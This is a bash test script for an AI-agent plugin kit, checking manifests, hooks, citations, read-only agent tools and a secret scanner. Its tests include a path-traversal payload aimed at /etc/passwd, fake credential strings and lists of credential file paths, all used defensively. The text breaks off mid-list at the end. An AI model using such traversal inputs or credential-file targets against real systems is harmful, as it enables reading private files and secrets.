#!/usr/bin/env bash
# The repository's verification checks, which stand in for a test suite: the kit has no build and
# no test runner. Every check prints a line starting with OK when it passes; any other line is a
# failure. The rules each check holds are the CONV-NNN rows of the "Review checklist" in CLAUDE.md.
#
# Run from anywhere: bash tests/verify.sh
cd "$(dirname "$0")/.." || exit 2

# Every manifest and marketplace file parses
for f in package.json .claude-plugin/marketplace.json .cursor-plugin/marketplace.json \
         .agents/plugins/marketplace.json plugins/*/.*-plugin/plugin.json; do
  python3 -c "import json,sys; json.load(open('$f'))" && echo "OK $f"
done

# Every skill folder has a SKILL.md, and the name matches the folder and is lowercase letters,
# numbers and single hyphens (CONV-005), so a name the harness would reject cannot pass by matching
for d in plugins/*/skills/*/; do
  n=$(basename "$d")
  if ! printf '%s\n' "$n" | grep -qE '^[a-z0-9]+(-[a-z0-9]+)*$'; then echo "BAD NAME $n"
  else grep -q "^name: $n$" "$d/SKILL.md" && echo "OK $n" || echo "MISMATCH $n"; fi
done

# Every atk skill starts its run trace from its workflow, naming its own folder, in both lines and
# directly under the override sentence, so nothing the run asks or does comes before its trace: a
# skill without the lines writes no trace, since rule 10 alone is not read. atkx skills do not follow
# rule 10. Line breaks are folded first, so a rewrap passes and a moved or broken line does not
python3 -c "
import glob, re
files, bad = sorted(glob.glob('plugins/atk/skills/*/SKILL.md')), []
for f in files:
    n = f.split('/')[3]
    body = open(f).read()
    w = re.sub(r'\s+', ' ', body[body.find('## Workflow'):])
    want = ('Before step 1, read \x60.atk/overrides/%s.md\x60 when it exists, per rule 7 of \x60shared/team-roles.md\x60. '
            'Then, before anything else, create this run\x27s trace, \x60<docs root>/derived/traces/%s/<run-id>.md\x60: '
            'read the kit\x27s \x60shared/run-trace.md\x60 and do what it says before the file, at each step, and at the close.') % (n, n)
    if want not in w: bad.append(f)
assert not bad, 'trace lines missing, broken, or not directly under the override sentence: %s' % bad
print('OK trace lines, %d skills' % len(files))"

# No SKILL.md below skills/<name>/: Codex would list it as a skill of its own
x=$(find plugins/*/skills -mindepth 3 -name SKILL.md)
test -z "$x" && echo "OK no nested SKILL.md" || echo "FAIL nested SKILL.md: $x"

# The checks CLAUDE.md keeps beside their own rules, over the tracked files, so the required job holds
# them: no em-dash in authored content (CONV-003), no other kit's ak: command (CONV-004), no
# hardcoded fill in a diagram (CONV-007), no atkx in plugins/atk/ outside atk:help and no symlink
# under plugins/ (CONV-011), and no git check-ignore -v whose exit status decides ignored. Each
# prints the lines it finds, as the grep in CLAUDE.md would
python3 - <<'PY'
import os, re, subprocess
files = subprocess.run(['git', 'ls-files', '-z'], capture_output=True, check=True).stdout.decode('utf-8').split('\0')
def lines(f):
    if not os.path.isfile(f) or os.path.islink(f): return []
    b = open(f, 'rb').read()
    return [] if b'\0' in b else b.decode('utf-8', 'replace').split('\n')
def check(name, pattern, keep):
    hits = ['%s:%d: %s' % (f, i, l.strip()[:120]) for f in files if f and keep(f) for i, l in enumerate(lines(f), 1) if re.search(pattern, l)]
    print('OK ' + name if not hits else 'FAIL ' + name + ':\n  ' + '\n  '.join(hits))
base = lambda f: f.rsplit('/', 1)[-1]
records = re.compile(r'^docs/(vi/)?(records|derived)/')
check('no em-dash (CONV-003)', chr(0x2014), lambda f: base(f) not in ('CLAUDE.md', 'CHANGELOG.md') and not records.match(f))
authored = lambda f: (f.startswith(('plugins/', 'docs/')) or f == 'README.md') and base(f) != 'CHANGELOG.md'
check('no command of another kit (CONV-004)', r'\bak:', lambda f: authored(f) and not re.match(r'^docs/(records|derived)/', f))
check('no hardcoded diagram fill (CONV-007)', r'style .* fill:#', lambda f: authored(f) and f != 'plugins/atk/shared/diagram-conventions.md')
check('atk names atkx only in atk:help (CONV-011)', r'\batkx\b', lambda f: f.startswith('plugins/atk/') and base(f) != 'CHANGELOG.md' and not f.startswith('plugins/atk/skills/help/'))
# git check-ignore -v exits 0 on a path a negated pattern re-includes, so only -q decides whether a
# path is ignored; the one -v kept is the Persistence sentence of artifact-paths.md, which reads it
check('no ignore decided by check-ignore -v', r'check-ignore[^`]*\s(-v|--verbose)\b(?!.*afterwards and read its)', lambda f: authored(f) and not records.match(f))
# A run names its file from the path in the skill it is reading, so that path says the form: six runs of
# atk:fix that read <date> there, and did not open Naming, all wrote 2026-12-26-<slug>.md
check('no atk file name written with <date>', r'<date>[-/_]|[-/_]<date>|<date>\.[a-z]', lambda f: f.startswith('plugins/atk/') and base(f) != 'CHANGELOG.md')
# A shipped line that names the benchmark's people hands the kit arm part of a hidden key
check('no benchmark person named in a plugin', r'\bBench (PM|Lead|Dev|QA)\b', lambda f: f.startswith('plugins/') and base(f) != 'CHANGELOG.md')
links = [os.path.join(r, n) for r, ds, fs in os.walk('plugins') for n in ds + fs if os.path.islink(os.path.join(r, n))]
print('OK no symlink under plugins/ (CONV-011)' if not links else 'FAIL symlinks under plugins/: %s' % links)
PY

# docs/ and docs/vi/ are mirrored; of the records, only the designs are
diff <(cd docs && find . -name '*.md' -not -path './vi/*' -not -path './derived/*' \
              \( -not -path './records/*' -o -path './records/design/*' \) | sort) \
     <(cd docs/vi && find . -name '*.md' | sort)

# Both registration files parse, the scripts are valid Node, and check-profile stays silent where a
# profile exists
for f in plugins/atk/hooks/hooks.json plugins/atk/hooks/codex-hooks.json; do
  python3 -c "import json,sys; json.load(open('$f'))" && echo "OK $f"
done
node --check plugins/atk/hooks/check-profile.mjs && node --check plugins/atk/hooks/load-overrides.mjs && echo "OK node"
out=$(CLAUDE_PROJECT_DIR="$PWD" CLAUDE_PLUGIN_DATA=$(mktemp -d) node plugins/atk/hooks/check-profile.mjs)
test -z "$out" && echo "OK silent with profile"   # fresh marker dir, so silence means the profile

# The walk, which the line above never reaches: this repository's own profile answers on the first
# check. Four cases, and the third is the one a proximity-only walk gets wrong.
t=$(mktemp -d); g=$(printf '.%s' git)
mkdir -p "$t/parent/$g" "$t/parent/.atk" "$t/parent/backend/$g" "$t/parent/stray/$g" "$t/ws/a/$g"
printf 'Shape: parent + members\n| backend | `backend/` | origin o/r | Team | clone |\n' \
  > "$t/parent/.atk/profile.md"
for c in "parent/backend:silent" "parent/stray:reminds" "ws:reminds"; do
  dir=${c%%:*}; want=${c##*:}
  out=$(CLAUDE_PROJECT_DIR="$t/$dir" CLAUDE_PLUGIN_DATA=$(mktemp -d) node plugins/atk/hooks/check-profile.mjs)
  got=silent; test -n "$out" && got=reminds
  test "$got" = "$want" && echo "OK $dir $want" || echo "FAIL $dir: wanted $want, got $got"
done
out=$(CLAUDE_PROJECT_DIR=$(mktemp -d) CLAUDE_PLUGIN_DATA=$(mktemp -d) node plugins/atk/hooks/check-profile.mjs)
test -z "$out" && echo "OK plain directory silent"; rm -rf "$t"

# load-overrides answers only for atk: skills, and cannot read outside .atk/overrides/.
# The ak:review and bare-review cases matter: atk's skill names are ordinary words, so a
# hook that ignored the namespace would hand this project's overrides to another kit.
for payload in '{"tool_name":"Bash","tool_input":{}}' \
               '{"tool_name":"Skill","tool_input":{"skill":"atk:no-such-skill"}}' \
               '{"tool_name":"Skill","tool_input":{"skill":"atk:../../../etc/passwd"}}' \
               '{"tool_name":"Skill","tool_input":{"skill":"ak:review"}}' \
               '{"tool_name":"Skill","tool_input":{"skill":"review"}}' \
               'not json'; do
  out=$(echo "$payload" | CLAUDE_PROJECT_DIR="$PWD" node plugins/atk/hooks/load-overrides.mjs)
  test "$out" = "{}" || echo "LEAK on: $payload"
done; echo "OK load-overrides quiet"

# An override that is a symlink out of .atk/overrides/, or an overrides directory that is one, is
# not read: the hook reads with Node, so nothing in the harness would ask before the target reached
# the agent. A symlink that stays inside the directory still loads.
t=$(mktemp -d); mkdir -p "$t/out" "$t/p/.atk/overrides" "$t/q/.atk"
echo outside > "$t/out/fix.md"; echo inside > "$t/p/.atk/overrides/real.md"
ln -s "$t/out/fix.md" "$t/p/.atk/overrides/fix.md"; ln -s real.md "$t/p/.atk/overrides/plan.md"
ln -s "$t/out" "$t/q/.atk/overrides"
for c in "p:fix:{}" "q:fix:{}"; do
  IFS=: read -r dir skill want <<< "$c"
  out=$(echo "{\"tool_name\":\"Skill\",\"tool_input\":{\"skill\":\"atk:$skill\"}}" \
    | CLAUDE_PROJECT_DIR="$t/$dir" node plugins/atk/hooks/load-overrides.mjs)
  test "$out" = "$want" && echo "OK $dir symlink out refused" || echo "LEAK $dir: $out"
done
echo '{"tool_name":"Skill","tool_input":{"skill":"atk:plan"}}' \
  | CLAUDE_PROJECT_DIR="$t/p" node plugins/atk/hooks/load-overrides.mjs | grep -q inside \
  && echo "OK symlink inside loads" || echo "FAIL symlink inside"; rm -rf "$t"

# Each harness gets the registration it can read. Claude Code: exec form, since shell form would
# break bare Windows. Codex: a string command, since Codex substitutes ${PLUGIN_ROOT} there and
# nowhere else, and an args array would reach Node as a literal path that does not exist. Every
# assertion is inside the one program on purpose: a shell test that ends in `&& echo OK` prints
# nothing when it fails, and nothing is what a block of twenty OK lines hides best.
python3 -c "
import json, os, re

def claude(h):
    assert h['command']=='node' and 'args' in h, 'hook must stay in exec form'
    return h['args'][0].rsplit('/', 1)[-1]

def codex(h):
    assert 'args' not in h, 'codex hook must carry its path in command'
    assert h['command'].startswith('node '), 'codex hook must stay Node'
    assert '\${PLUGIN_ROOT}' in h['command'], 'codex hook must use \${PLUGIN_ROOT}'
    return re.search('[^/]+[.]mjs', h['command']).group(0)

def registered(path, script_of):
    return {(event, group.get('matcher'), script_of(h))
            for event, groups in json.load(open(path))['hooks'].items()
            for group in groups for h in group['hooks']}

a = registered('plugins/atk/hooks/hooks.json', claude)
b = registered('plugins/atk/hooks/codex-hooks.json', codex)
assert a == b, 'the two registrations have drifted apart: %s' % sorted(a ^ b)
for event, matcher, script in sorted(a):
    assert os.path.exists('plugins/atk/hooks/' + script), 'no such hook script: plugins/atk/hooks/' + script
assert json.load(open('plugins/atk/.codex-plugin/plugin.json')).get('hooks') == './hooks/codex-hooks.json', \
    'the Codex manifest must point its hooks key at ./hooks/codex-hooks.json'
print('OK registration, %d hooks in both files' % len(a))"

# The marketplaces and the plugins agree: every plugins/<name>/ is listed in all three marketplace
# files and is a release package, every listed source is a plugin of that name, no marketplace entry
# carries a version, no manifest path leaves its plugin, and atkx still declares atk. Each of these is
# true by construction today and silent when it stops being true, which is why it is asserted here
python3 -c "
import glob, json, os
plugins = sorted(os.path.basename(d.rstrip('/')) for d in glob.glob('plugins/*/'))
packages = json.load(open('release-please-config.json'))['packages']
assert sorted(packages) == ['plugins/' + p for p in plugins], 'release packages: %s' % sorted(packages)
for f in ('.claude-plugin/marketplace.json', '.cursor-plugin/marketplace.json',
          '.agents/plugins/marketplace.json'):
    entries = json.load(open(f))['plugins']
    assert sorted(e['name'] for e in entries) == plugins, '%s lists %s' % (f, [e['name'] for e in entries])
    for e in entries:
        assert 'version' not in e, '%s: %s carries a version' % (f, e['name'])
        src = e['source']['path'] if isinstance(e['source'], dict) else e['source']
        assert os.path.normpath(src) == 'plugins/' + e['name'], '%s: %s source %r' % (f, e['name'], src)
manifests = glob.glob('plugins/*/.*-plugin/plugin.json')
assert len(manifests) == 3 * len(plugins), 'expected three manifests per plugin: %s' % sorted(manifests)
PATH_KEYS = ('skills', 'hooks', 'composerIcon', 'logo')
for m in manifests:
    root = m.split('/.', 1)[0]
    assert json.load(open(m))['name'] == os.path.basename(root), m + ': name differs from its folder'
    def paths(o, key=None):
        if isinstance(o, dict): return [x for k, v in o.items() for x in paths(v, k)]
        if isinstance(o, list): return [x for v in o for x in paths(v, key)]
        return [o] if isinstance(o, str) and (key in PATH_KEYS or o.startswith(('./', '../', '/'))) else []
    for v in paths(json.load(open(m))):
        assert not v.startswith('/') and '..' not in v.split('/') and os.path.exists(os.path.join(root, v)), '%s: %s' % (m, v)
assert json.load(open('plugins/atkx/.claude-plugin/plugin.json')).get('dependencies') == ['atk'], \
    'atkx must declare atk as its dependency'
print('OK marketplaces and plugins agree, %d plugins' % len(plugins))"

# A plugin reads nothing outside itself. Every shared/ or references/ file a plugin file cites exists
# inside that plugin, and no plugin file names one of this repository's own documents or climbs out
# with ../../../. A citation that resolves nowhere fails nothing else: atk:init, for one, would
# propose an empty Approves column with every other check green. A link to the repository on GitHub
# is a pointer for a reader, not a read, and is allowed
python3 -c "
import glob, os, re
own = [f for f in glob.glob('docs/**/*.md', recursive=True)
       if not f.startswith(('docs/vi/', 'docs/derived/', 'docs/records/'))]
cite = re.compile(r'(?:(?<![\w./-])|(?<=<kit>/))(?:\.\./)*(plugins/[\w-]+/)?(?:skills/([\w-]+)/)?(shared|references)/([\w.-]+\.(?:md|tsv|sh))')
bad, n = [], 0
for p in sorted(d.rstrip('/') for d in glob.glob('plugins/*/')):
    for f in [os.path.join(d, x) for d, _, xs in os.walk(p) for x in xs]:
        if not f.endswith(('.md', '.mjs', '.sh', '.json', '.tsv')) or f.endswith('CHANGELOG.md'):
            continue
        parts = os.path.relpath(f, p).split('/')
        skill = parts[1] if parts[0] == 'skills' and len(parts) > 2 else None
        for i, line in enumerate(open(f), 1):
            where = '%s:%d' % (f, i)
            if 'github.com/' not in line:
                bad += ['%s: names %s' % (where, d) for d in own if d in line]
                if '../../../' in line: bad.append(where + ': climbs out of the plugin')
            for m in cite.finditer(line):
                n += 1
                home, other, kind, name = m.groups()
                if home and home != p + '/':
                    bad.append('%s: cites another plugin, %s' % (where, m.group(0))); continue
                if kind == 'shared':
                    target = os.path.join(p, 'shared', name)
                elif other or skill:
                    target = os.path.join(p, 'skills', other or skill, 'references', name)
                else:
                    bad.append('%s: references/ outside a skill, %s' % (where, m.group(0))); continue
                if not os.path.exists(target): bad.append('%s: %s resolves to %s, which does not exist' % (where, m.group(0), target))
assert not bad, chr(10).join(bad)
print('OK plugins read nothing outside themselves, %d citations resolved' % n)"

# .github/labeler.yml stays true to the tree: every glob matches a tracked file, and every skill folder
# of either plugin has its own skill: entry globbing the plugin it is in, and no entry names a skill
# that is gone. A glob that matches nothing never labels anything, and nothing reports it. The two
# kits share the skill: namespace, so a folder name used in both plugins fails here
python3 -c "
import glob, os, re, subprocess
text = open('.github/labeler.yml').read()
tracked = subprocess.run(['git', 'ls-files'], capture_output=True, text=True, check=True).stdout.split()
globs = [g for line in re.findall(r'any-glob-to-any-file: (.+)', text) for g in re.findall(r\"'([^']+)'\", line)]
def rx(g):
    return re.compile('^' + re.escape(g).replace(r'\*\*', '.*').replace(r'\*', '[^/]*') + '$')
dead = [g for g in globs if not any(rx(g).match(f) for f in tracked)]
assert not dead, 'labeler globs matching no tracked file: %s' % dead
labelled = set(re.findall(r\"^'skill: ([\w-]+)':\", text, re.M))
homes = {}
for d in glob.glob('plugins/*/skills/*/'):
    homes.setdefault(os.path.basename(d.rstrip('/')), []).append(d.split('/')[1])
shared = sorted(s for s, ps in homes.items() if len(ps) > 1)
assert not shared, 'skill folder names used in both plugins: %s' % shared
folders = set(homes)
assert labelled == folders, 'skill labels and folders differ: %s' % sorted(labelled ^ folders)
for s in folders:
    g = 'plugins/%s/skills/%s/**' % (homes[s][0], s)
    assert g in globs, 'skill: %s has no glob %s' % (s, g)
print('OK labeler, %d globs, %d skills' % (len(globs), len(folders)))"

# atk:help's list of atkx skills names every atkx skill folder and nothing else. atk:help is the one skill
# under plugins/atk/ that may name atkx, and a row for a skill that is gone sends the asker to a
# command that does not exist
python3 -c "
import glob, os, re
rows = set(re.findall(r'^\| \x60atkx:([\w-]+)\x60 \|', open('plugins/atk/skills/help/references/atkx-skills.md').read(), re.M))
folders = {os.path.basename(d.rstrip('/')) for d in glob.glob('plugins/atkx/skills/*/')}
assert rows == folders, 'atkx-skills.md and plugins/atkx/skills/ differ: %s' % sorted(rows ^ folders)
assert 'references/atkx-skills.md' in open('plugins/atk/skills/help/SKILL.md').read(), 'help no longer reads atkx-skills.md'
print('OK atk:help knows %d atkx skills' % len(rows))"

# Every copy of an atk rule inside atkx is still its origin's words. An install copies one plugin, so
# atkx keeps its own copy of what it must obey, between a line naming the origin by GitHub link and
# an end line. Each block must appear in the origin section that link names, as one contiguous run,
# after whitespace is folded and every citation, bare path or GitHub link, is reduced to its file
# name. A block starts at the first line of its section, unless its marker says after and quotes the
# words that come just before it there, and runs to the end of its section, unless its marker says
# up to and quotes the words that follow it there. So a row added to the unread-path table, a rule
# appended to a copied section, or a paragraph put in front of one, fails here until atkx follows,
# and a marker the pattern cannot read fails as one, since every marker line must be a block
python3 -c "
import glob, re
cite = re.compile(r'\x60?(?:https://github\.com/\S*?/)?(?:[\w.-]+/)*([\w.-]+\.(?:md|tsv))\x60?')
norm = lambda s: ' '.join(cite.sub(r'\1', s).split())
slug = lambda h: re.sub(r'[^\w\- ]', '', h.strip().lower()).replace(' ', '-')
block = re.compile(r'^<!-- copied from https://github\.com/lamngockhuong/aiteamkit/blob/main/(plugins/atk/[\w./-]+\.md)#([\w-]+)(?:, after \x22([^\x22]+)\x22)?(?:, up to \x22([^\x22]+)\x22)? -->\n(.*?)\n<!-- end of copy -->$', re.S | re.M)
def section(src, anchor):
    lines, heads, fence = open(src).read().split(chr(10)), [], False
    for i, l in enumerate(lines):
        if l.startswith('\x60\x60\x60'): fence = not fence
        elif not fence and re.match(r'#+ ', l): heads.append((i, len(l) - len(l.lstrip('#')), slug(l.lstrip('#'))))
    hit = [(i, lv) for i, lv, h in heads if h == anchor]
    if not hit: return None
    i, lv = hit[0]
    return norm(chr(10).join(lines[i + 1:next((j for j, l2, _ in heads if j > i and l2 <= lv), len(lines))]))
bad, n, markers = [], 0, 0
for f in sorted(glob.glob('plugins/atkx/**/*.md', recursive=True)):
    text = open(f).read()
    markers += len(re.findall(r'^<!-- copied from', text, re.M))
    for m in block.finditer(text):
        n += 1
        src, anchor, after, upto, body = m.groups()
        sec = section(src, anchor)
        if sec is None: bad.append('%s: no section %s#%s' % (f, src, anchor)); continue
        nb = norm(body); present = nb in sec
        starts = norm(after) + ' ' + nb in sec if after else sec.startswith(nb)
        ends = nb + ' ' + norm(upto) in sec if upto else sec.endswith(nb)
        if present and not starts:
            bad.append('%s: copy of %s#%s no longer starts %s' % (f, src, anchor, 'after ' + repr(after) if after else 'at the start of its section')); continue
        if present and not ends:
            bad.append('%s: copy of %s#%s no longer runs to %s' % (f, src, anchor, repr(upto) if upto else 'the end of its section')); continue
        if not present:
            first = next((l for l in body.split(chr(10)) if l.strip() and norm(l) not in sec), 'the lines are all there, out of order')
            bad.append('%s: copy of %s#%s differs at: %s' % (f, src, anchor, first.strip()[:100]))
assert n, 'no copy found in atkx'
assert markers == n, '%d copied from lines but %d blocks read: a marker the pattern does not match is checked by nothing' % (markers, n)
assert not bad, chr(10).join(bad)
print('OK atkx copies match their atk origins, %d blocks' % n)"

# atkx:doc-audit's citation check holds the unread-path patterns itself, since it cannot read a
# reference at run time; its marked array must be the Pattern cells of the origin table, in order
python3 -c "
import re
src = open('plugins/atkx/skills/doc-audit/scripts/cite-check.mjs').read()
arr = re.search(r'// unread-paths: begin.*?\n(.*?)\n// unread-paths: end', src, re.S).group(1)
got = re.findall(r'^  \x22(.*)\x22,$', arr, re.M)
sec = open('plugins/atk/shared/secret-scan.md').read().split('## Paths that are a finding on their own')[1].split(chr(10) + '## ')[0]
want = [r.split(' | ')[0][2:] for r in sec.split(chr(10)) if r.startswith('| \x60')]
assert got == want, 'cite-check.mjs unread-path rows differ from the origin table: %s' % ([w for w in want if w not in got] + [g for g in got if g not in want])
print('OK doc-audit unread-path array matches its origin, %d rows' % len(got))"

# atkx:doc-audit's citation check on its fixture, copied into a scratch repository since the script
# resolves citations against the repository holding the document. The cases that cannot be committed
# are built there at run time: a .env and a .ENV, a key beside a .pub, a .sql over a megabyte, a link
# to the .env, a link and a ../ path out of the repository, and a cited line holding a secret-shaped
# value. No value of either kind, and no line of a cited file, may reach the output. Its names.md
# cites by name, a declaration, a following #name, a heading's anchor and a configuration key
python3 -c "
import json, os, shutil, subprocess, tempfile
script = os.path.abspath('plugins/atkx/skills/doc-audit/scripts/cite-check.mjs')
fx = 'tests/doc-audit-fixtures/cite'
t = tempfile.mkdtemp()
try:
    r = os.path.join(t, 'repo'); shutil.copytree(fx, r)
    def put(p, s):
        os.makedirs(os.path.dirname(os.path.join(r, p)), exist_ok=True); open(os.path.join(r, p), 'w').write(s)
    subprocess.run(['git', 'init', '-q'], cwd=r, check=True)
    fake_value = 'ZZCITE' + 'SECRETVALUE123456'; envval = 'ZZENV' + 'VALUE987'
    put('.env', 'X=' + envval + chr(10)); put('config/.ENV', 'X=' + envval + chr(10))
    put('keys/deploy', envval + chr(10)); put('keys/deploy.pub', 'ssh-ed25519 AAAA' + chr(10))
    put('data/dump.sql', 'x' * 1100000); put('data/small.sql', 'select 1;' + chr(10))
    for p_ in ('certs/server.pem', 'config/serviceAccountKey.json', 'config/secrets.yml', '.netrc', 'home/.git-credentials',
               'home/.aws/credentials', 'home/.kube/config', 'infra/terraform.tfstate'):
        put(p_, envval + chr(10))
    put('config/.env.example', 'X=' + chr(10))
    put('src/config.js', '// config' + chr(10) + 'export const API_' + 'KEY' + chr(32) + chr(61) + chr(32) + chr(34) + fake_value + chr(34) + ';' + chr(10))
    subprocess.run(['git', 'add', '-A'], cwd=r, check=True)
    os.symlink('../.env', os.path.join(r, 'docs', 'env-link')); os.makedirs(os.path.join(t, 'outdir'))
    os.symlink('../../outdir', os.path.join(r, 'docs', 'out-link'))
    p = subprocess.run(['node', script, '--exclude', 'docs/vi', 'docs'], capture_output=True, text=True, cwd=r)
    assert p.returncode == 0, 'cite-check failed: %s' % p.stderr
    got = {d['path']: d for d in json.loads(p.stdout)['documents']}
    want = json.load(open(fx + '/expected.json'))
    assert set(got) == set(want['documents']), 'documents %s, expected %s: --exclude did not leave the mirror out' % (sorted(got), sorted(want['documents']))
    for doc, rows in want['documents'].items():
        cites = got[doc]['citations']
        assert len(cites) == len(rows), '%s: %d citations, expected %d' % (doc, len(cites), len(rows))
        for c, w in zip(cites, rows):
            assert all(c.get(k) == v for k, v in w.items()), '%s: line %d gave %s, expected %s' % (doc, c['line'], c, w)
        counts = {k: got[doc]['counts'][k] for k in want['counts'][doc]}
        assert counts == want['counts'][doc], '%s: counts %s, expected %s' % (doc, counts, want['counts'][doc])
    body = open(os.path.join(fx, 'src', 'app.js')).read().split(chr(10))
    leak = [x for x in [fake_value, envval] + [l.strip() for l in body if len(l.strip()) > 8] if x in p.stdout + p.stderr]
    assert not leak, 'cite-check printed a value or a line of a cited file: %s' % leak
    p = subprocess.run(['node', script, '--code', 'src', 'docs/guide.md'], capture_output=True, text=True, cwd=r)
    row = [c for c in json.loads(p.stdout)['documents'][0]['citations'] if c['line'] == 18]
    assert row and row[0]['target'] == 'README.md', 'a root-relative link resolved from the code root: %s' % row
    p = subprocess.run(['node', script, '--code', '../outdir', 'docs'], capture_output=True, text=True, cwd=r)
    assert p.returncode == 2 and not p.stdout, 'a --code leaving the repository was not refused'
    assert got['docs/edge.md']['unclosedFence'] == 13, 'an unclosed fence was not reported: %s' % got['docs/edge.md']['unclosedFence']
    assert got['docs/comment.md']['unclosedComment'] == 3, 'an unclosed comment was not reported: %s' % got['docs/comment.md']['unclosedComment']
    # A FIFO is neither read as a document nor as a cited file: both are reported unreadable, and the run goes on
    os.mkfifo(os.path.join(r, 'docs', 'pipe.md')); os.mkfifo(os.path.join(r, 'src', 'pipe.js'))
    put('docs/cites-pipe.md', 'The handler is in \x60src/pipe.js:1\x60.' + chr(10))
    p = subprocess.run(['node', script, 'docs/pipe.md', 'docs/cites-pipe.md'], capture_output=True, text=True, cwd=r, timeout=20)
    out = {d['path']: d for d in json.loads(p.stdout)['documents']}
    assert out['docs/pipe.md']['status'] == 'unreadable', 'a FIFO document was not reported unreadable: %s' % out['docs/pipe.md']['status']
    assert [c['status'] for c in out['docs/cites-pipe.md']['citations']] == ['unreadable'], 'a cited FIFO was not reported unreadable: %s' % out['docs/cites-pipe.md']['citations']
    for bad_args, why in ((['--exclude', 'docs/vii', 'docs'], 'an --exclude that does not exist'), (['--code', 'nowhere', 'docs'], 'a --code that does not exist'),
                          (['docs', '--code'], 'a --code with no value'), (['--bogus', 'docs'], 'an unknown flag')):
        p = subprocess.run(['node', script] + bad_args, capture_output=True, text=True, cwd=r)
        assert p.returncode == 2 and not p.stdout and 'Error' not in p.stderr, '%s was not refused with exit 2: %s' % (why, p.stderr[:200])
finally:
    shutil.rmtree(t)
print('OK doc-audit cite-check fixture, %d documents' % len(got))"

# atkx:doc-audit's tally on its sample tables: the counts of a valid table, with and without --final,
# every malformed row refused by its document and line, --final refusing a table the second read has
# not reached, a file named as an argument refused, and --report-dir making a directory readable by
# the user alone, removed at the end
python3 -c "
import json, os, shutil, stat, subprocess
script = 'plugins/atkx/skills/doc-audit/scripts/tally.mjs'; fx = 'tests/doc-audit-fixtures/tally'
def run(name, *flags):
    p = subprocess.run(['node', script] + list(flags), stdin=open(os.path.join(fx, name)), capture_output=True, text=True)
    return p.returncode, json.loads(p.stdout)
def refused(code, out, want):
    got = [(e['row'], e['reason']) for e in out.get('errors', [])]
    return code == 1 and len(got) == len(want) and all(r == wr and wt in t for (r, t), (wr, wt) in zip(got, want)), got
expected = json.load(open(fx + '/expected.json'))
for name, want in sorted(expected.items()):
    if 'errors' in want:
        ok, got = refused(*run(name), want['errors'])
        assert ok, '%s: %s' % (name, got)
        continue
    code, out = run(name)
    assert code == 0 and out['documents'] == want['documents'], '%s: %s' % (name, out)
    code, out = run(name, '--final')
    if want['final']:
        assert code == 0 and out['documents'] == want['documents'], '%s --final: %s' % (name, out)
    else:
        ok, got = refused(code, out, want['finalErrors'])
        assert ok, '%s --final: %s' % (name, got)
p = subprocess.run(['node', script, 'table.md'], stdin=subprocess.DEVNULL, capture_output=True, text=True)
assert p.returncode == 2 and not p.stdout, 'tally took a file argument instead of refusing it: %s' % p.stdout[:200]
p = subprocess.run(['node', script, '--report-dir'], capture_output=True, text=True)
d = json.loads(p.stdout)['path']
mode = stat.S_IMODE(os.stat(d).st_mode)
shutil.rmtree(d)
assert p.returncode == 0 and (os.name == 'nt' or mode == 0o700), 'report directory mode %o, not 700' % mode
print('OK doc-audit tally fixtures, %d tables, report directory 0700' % len(expected))"

# atkx:request-audit's scripts against a stand-in for a page, with no browser: names that carry no id or
# value, a resource list past its 250 entries counted in full or marked short, a reload or a page left
# never taken for a page that asks nothing, a fixed window, a HAR file, and a comparison refused when the
# conditions differ. trial.mjs beside it needs a Chromium and is run by hand
out=$(node tests/request-audit-fixtures/check.mjs 2>&1) && echo "$out" || { echo "FAIL request-audit scripts"; printf '%s\n' "$out" | sed 's/^/  /'; }

# Every agent a plugin ships is named for its file and holds the three reading tools and no other,
# which is the whole of what keeps it from editing or running anything on Claude Code, and
# says readonly, which is the line Cursor reads. The read-only reviewer also keeps omitClaudeMd, without
# which each one loads the whole of the user's and the project's CLAUDE.md files at startup
python3 -c "
import glob, os
for f in sorted(glob.glob('plugins/*/agents/*.md')):
    fm = dict(l.split(':', 1) for l in open(f).read().split('---')[1].strip().splitlines())
    assert fm['name'].strip() == os.path.basename(f)[:-3], '%s: name %s' % (f, fm['name'])
    assert fm['tools'].strip() == 'Read, Grep, Glob', '%s: tools %s' % (f, fm['tools'])
    assert 'disallowedTools' not in fm, f + ': a path deny removes the whole tool'
    assert fm.get('readonly', '').strip() == 'true', f + ': readonly is what Cursor reads'
    if fm['name'].strip() == 'read-only-reviewer':
        assert fm.get('omitClaudeMd', '').strip() == 'true', f + ': omitClaudeMd: true is missing, so it loads every CLAUDE.md file'
    print('OK agent ' + f)"

# The secret scan, run as its reference says, the script by its path: every shape is found, a masked value, ordinary
# code, a read from the environment and a variable interpolated into a header or a URL are not, a
# file rule 9 names is reported by name and never read, whatever directory it sits in, a staged
# deletion of one is not, a credential store is one of them, a rename of one is reported with its
# content unread, `.env.example` and `.env.template` are scanned, a URL carrying a password is found
# and one with an @ in its path is not, the location is printed and the value never is,
# the scan covers the whole repository from a subdirectory, the user's diff and signature settings
# change nothing, a git failure or an unknown mode fails the scan, and all four modes find what they
# should. The mask mode leaves no value in the diff it writes, in a hunk header or in the body of a
# private key, its first line inside the hunk or not, carries an untracked file in its working-tree
# form without touching the index, and names each masked line by the side it was on. A rename or a
# copy of a rule 9 file is named and left unread in every mode, a plain mv in the working tree and a
# path git quotes included, the staged mask shows no deleted or removed value, a dump and a file
# beside a .pub stay out of the masked diff, deleted, renamed, copied or left without its .pub, and with
# a path git quotes, a file git treats as binary is named, a path holding a
# colon is split where it ends, and the working-tree mask works before the first commit. atk:security's
# scripts/lib/secret-shapes.mjs, which restates this script, gives every line the labels the tree
# mode gives it, and keeps the script's lists of files, word for word, and its rules for the files it
# never reads. Values are built from pieces, so this file is not itself a hit
python3 -c "
import json, os, pathlib, re, shutil, subprocess, tempfile
script = os.path.abspath('plugins/atk/shared/secret-scan.sh'); block = open(script).read()
q, e, a, d = chr(34), chr(61), chr(39), chr(36)
hit = ['GITHUB_TO' + 'KEN' + e + 'abcdef123', 'DB_PA' + 'SS' + e + 'x', 'Authorization: Bea' + 'rer opaque123',
       'k sk_' + 'live_ZZFAKE1234', 'AK' + 'IA' + 'ZZFAKEZZFAKEZZFA', '-----BEGIN RSA PRIV' + 'ATE KEY----- -----END RSA PRIVATE KEY-----',
       'ey' + 'JhbGciOiJIUzI1NiJ9.ey' + 'JzdWIiOiIxMjMifQ.c2lnbmF0dXJl', 'postgres://u:ZZPW' + '@host/db',
       'const pass' + 'word ' + e + ' ' + q + 'hunter22x' + q, 'A' + e + '<redacted: password> STRIPE_KE' + 'Y' + e + 'sk_test_ZZ',
       'DB_PASS' + 'WORD' + e + 'admin@ZZ24', 'PASS' + 'WORD' + e + 'Summer-ZZ24!', 'PASS' + 'WORD' + e + 'Hunter',
